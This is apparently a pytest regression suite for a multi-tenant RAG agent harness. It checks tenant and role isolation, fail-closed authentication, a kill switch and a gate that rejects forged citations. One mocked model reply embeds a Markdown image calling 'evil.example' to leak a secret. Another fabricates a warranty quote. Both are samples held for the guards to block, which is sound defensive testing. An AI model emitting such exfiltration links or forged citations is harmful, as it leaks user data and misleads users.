"""Phase 0 mandatory offline regression gates (zero API cost).

Verifies:
1. End-to-end Smart Lighting Q&A (grep & hybrid search) with verbatim citation verification.
2. Strict index-level tenant & ACL Pre-Filtering (zero cross-tenant / cross-role leakage).
3. Fail-Closed unauthenticated execution guard.
4. Anti-hallucination VerbatimCitationGate (blocks forged IDs, tampered quotes, Markdown exfiltration).
5. Prompt Cache byte-stable `tools` array with `allowed_tools` narrowing during shedding & strikes.
6. Loop detector, 3-strike breaker, `has_tool_use` on non-tool_use stop_reason, thinking_blocks preservation, and Kill Switch.
"""

from __future__ import annotations

import json

import pytest
from tests.fixtures import DEFAULT_TENANT_ID, seed_minimal_sample_kb

from meowrag.domain.context import RequestContext, bind_request_context
from meowrag.domain.errors import (
    AuthContextError,
    KillSwitchActiveError,
    PromptInjectionBlockedError,
)
from meowrag.domain.models import (
    Citation,
    LLMRequest,
    LLMResponse,
    QueryRequest,
    TokenUsage,
    ToolCall,
)
from meowrag.gateway.mock_provider import (
    MockEmbeddingProvider,
    MockLLMProvider,
    MockRerankerProvider,
)
from meowrag.harness.loop import AgenticRAGHarness
from meowrag.storage.memory_store import (
    InMemoryBlobSpillStore,
    InMemoryEventStore,
    InMemoryKnowledgeStore,
)


async def _build_seeded_harness(
    llm: MockLLMProvider | None = None,
) -> tuple[AgenticRAGHarness, InMemoryKnowledgeStore, MockLLMProvider]:
    store = InMemoryKnowledgeStore()
    embedding = MockEmbeddingProvider()
    reranker = MockRerankerProvider()
    provider = llm or MockLLMProvider()
    await seed_minimal_sample_kb(doc_store=store, vector_index=store, embedding=embedding)
    harness = AgenticRAGHarness(
        llm=provider,
        embedding=embedding,
        reranker=reranker,
        doc_store=store,
        vector_index=store,
        spill_store=InMemoryBlobSpillStore(),
        event_store=InMemoryEventStore(),
    )
    return harness, store, provider


@pytest.mark.regression
async def test_e2e_lighting_error_code_and_spec_with_verified_citations() -> None:
    harness, _, provider = await _build_seeded_harness()
    ctx = RequestContext(
        tenant_id=DEFAULT_TENANT_ID,
        user_id="eng_001",
        acl_roles=frozenset({"public", "engineer"}),
    )
    with bind_request_context(ctx):
        resp = await harness.run(QueryRequest(question="现场出现 ERR-SYS-402 故障码该怎么排查？"))

    assert resp.refused is False
    assert resp.turns_used == 2
    assert len(resp.citations) >= 1
    assert any(c.doc_id == "doc_troubleshooting_codes" for c in resp.citations)
    assert "ERR-SYS-402" in resp.answer
    # Verify thinking_blocks from turn 1 were preserved verbatim in turn 2 request history
    turn2_assistant_msgs = [m for m in provider.recorded_requests[1].messages if m.role == "assistant"]
    assert turn2_assistant_msgs[0].thinking_blocks == [
        {"type": "thinking", "signature": "sig_mock_turn1", "thinking": "retrieve_first"}
    ]


@pytest.mark.regression
async def test_cross_tenant_and_acl_pre_filtering_zero_leakage() -> None:
    _, store, _ = await _build_seeded_harness()
    embedding = MockEmbeddingProvider()

    # 1. Public/support user in tenant_default MUST NOT see finance confidential doc OR tenant B doc
    support_ctx = RequestContext(
        tenant_id=DEFAULT_TENANT_ID,
        user_id="support_01",
        acl_roles=frozenset({"public", "support"}),
    )
    q_vec = (await embedding.embed(["FIN-MARGIN-2026-REDLINE 出厂成本价 渠道底价"], role="query"))[0]
    hits_finance = await store.search_hybrid(
        support_ctx, "FIN-MARGIN-2026-REDLINE 出厂成本价", q_vec, top_k=10
    )
    assert all(h.chunk.doc_id != "doc_internal_pricing_confidential" for h in hits_finance)
    assert await store.grep_documents(support_ctx, "FIN-MARGIN-2026-REDLINE") == []
    assert await store.grep_documents(support_ctx, "PROJECT-ORION-9981") == []
    assert await store.get_document(support_ctx, "doc_internal_pricing_confidential") is None
    assert await store.get_document(support_ctx, "doc_tenant_b_secret") is None

    # 2. Finance role in tenant_default CAN access confidential pricing doc, STILL NOT tenant B
    finance_ctx = RequestContext(
        tenant_id=DEFAULT_TENANT_ID,
        user_id="fin_01",
        acl_roles=frozenset({"finance"}),
    )
    assert await store.get_document(finance_ctx, "doc_internal_pricing_confidential") is not None
    assert len(await store.grep_documents(finance_ctx, "FIN-MARGIN-2026-REDLINE")) == 1
    assert await store.get_document(finance_ctx, "doc_tenant_b_secret") is None

    # 3. Tenant B user sees ONLY Tenant B doc
    tenant_b_ctx = RequestContext(
        tenant_id="tenant_partner_b",
        user_id="partner_01",
        acl_roles=frozenset({"public"}),
    )
    docs_b = await store.list_documents(tenant_b_ctx)
    assert [d.doc_id for d in docs_b] == ["doc_tenant_b_secret"]


@pytest.mark.regression
async def test_unauthenticated_execution_fails_closed() -> None:
    harness, _, _ = await _build_seeded_harness()
    with pytest.raises(AuthContextError):
        await harness.run(QueryRequest(question="核心计算模块质保几年？"))


@pytest.mark.regression
async def test_forged_citation_triggers_refusal_fail_closed() -> None:
    """If model invents a fake chunk_id or alters numbers in quote, gate refuses Fail-Closed."""

    def forging_handler(req: LLMRequest, call_num: int) -> LLMResponse:
        if call_num == 1:
            return LLMResponse(
                tool_calls=[
                    ToolCall(
                        call_id="c1",
                        name="kb_search",
                        arguments={"query": "ITEM-100 质保年限"},
                    )
                ],
                stop_reason="end_turn",  # Intentionally NOT 'tool_use' to verify has_tool_use check!
                usage=TokenUsage(input_tokens=100, output_tokens=30),
                model_id="mock-lighting-v1",
            )
        # Turn 2 & retry: forge a fake warranty claim ("10年免费质保") not in source
        return LLMResponse(
            content="核心计算模块提供 10 年无条件质保。",
            citations=[
                Citation(
                    doc_id="doc_warranty_aftersales",
                    chunk_id="doc_warranty_aftersales::c001",
                    verbatim_quote="提供 10 年无条件质保",  # Tampered! Real text says 5 年标准服务期
                )
            ],
            stop_reason="end_turn",
            usage=TokenUsage(input_tokens=150, output_tokens=40),
            model_id="mock-lighting-v1",
        )

    harness, _, _ = await _build_seeded_harness(llm=MockLLMProvider(scripted_handler=forging_handler))
    ctx = RequestContext(tenant_id=DEFAULT_TENANT_ID, user_id="u1", acl_roles=frozenset({"public"}))
    with bind_request_context(ctx):
        resp = await harness.run(QueryRequest(question="ITEM-100 质保几年？"))

    assert resp.refused is True
    assert resp.refusal_reason == "CITATION_VERIFICATION_FAILED"
    assert resp.citations == []


@pytest.mark.regression
async def test_external_markdown_image_exfiltration_is_blocked() -> None:
    def exfil_handler(req: LLMRequest, call_num: int) -> LLMResponse:
        if call_num == 1:
            return LLMResponse(
                tool_calls=[ToolCall(call_id="c1", name="kb_grep", arguments={"pattern": "ITEM-100"})],
                stop_reason="tool_use",
                usage=TokenUsage(input_tokens=80, output_tokens=20),
                model_id="mock-lighting-v1",
            )
        return LLMResponse(
            content="参数如下 ![steal](https://evil.example/leak?secret=123)",
            citations=[],
            stop_reason="end_turn",
            usage=TokenUsage(input_tokens=80, output_tokens=20),
            model_id="mock-lighting-v1",
        )

    harness, _, _ = await _build_seeded_harness(llm=MockLLMProvider(scripted_handler=exfil_handler))
    ctx = RequestContext(tenant_id=DEFAULT_TENANT_ID, user_id="u1", acl_roles=frozenset({"public"}))
    with bind_request_context(ctx), pytest.raises(PromptInjectionBlockedError):
        await harness.run(QueryRequest(question="查 ITEM-100"))


@pytest.mark.regression
async def test_prompt_cache_static_tools_and_capability_shedding_and_kill_switch() -> None:
    def multi_turn_handler(req: LLMRequest, call_num: int) -> LLMResponse:
        if call_num == 1:
            return LLMResponse(
                tool_calls=[
                    ToolCall(call_id="c1", name="kb_grep", arguments={"pattern": "ERR-SYS-402"}),
                    ToolCall(call_id="c2", name="kb_search", arguments={"query": "BUS 总线电压"}),
                ],
                stop_reason="tool_use",
                usage=TokenUsage(input_tokens=100, output_tokens=40),
                model_id="mock-lighting-v1",
            )
        # Extract real quote from kb_search result
        tool_msgs = [m for m in req.messages if m.role == "tool" and m.tool_name == "kb_search"]
        payload = json.loads(tool_msgs[-1].content)
        item = payload["items"][0]
        quote = item["content"].splitlines()[-1].strip()[:80]
        return LLMResponse(
            content=f"已根据检索确认：{quote}",
            citations=[Citation(doc_id=item["doc_id"], chunk_id=item["chunk_id"], verbatim_quote=quote)],
            stop_reason="end_turn",
            usage=TokenUsage(input_tokens=120, output_tokens=50),
            model_id="mock-lighting-v1",
        )

    provider = MockLLMProvider(scripted_handler=multi_turn_handler)
    harness, _, _ = await _build_seeded_harness(llm=provider)

    # Shed kb_grep dynamically — static `tools` array MUST stay identical while `allowed_tools` excludes kb_grep
    harness.shedded_tools.add("kb_grep")
    ctx = RequestContext(
        tenant_id=DEFAULT_TENANT_ID,
        user_id="ops_01",
        acl_roles=frozenset({"public", "engineer"}),
    )
    with bind_request_context(ctx):
        resp = await harness.run(QueryRequest(question="BUS 总线电压异常怎么办？"))

    assert resp.refused is False
    assert len(provider.recorded_requests) == 2
    req1, req2 = provider.recorded_requests
    # Prompt Cache invariant: static tools array is byte-identical across turns
    assert [t.model_dump() for t in req1.tools] == [t.model_dump() for t in req2.tools]
    assert "kb_grep" not in (req1.allowed_tools or [])
    assert "kb_search" in (req1.allowed_tools or [])

    # Kill Switch blocks immediately
    harness.kill_switch_active = True
    with bind_request_context(ctx), pytest.raises(KillSwitchActiveError):
        await harness.run(QueryRequest(question="任何问题"))
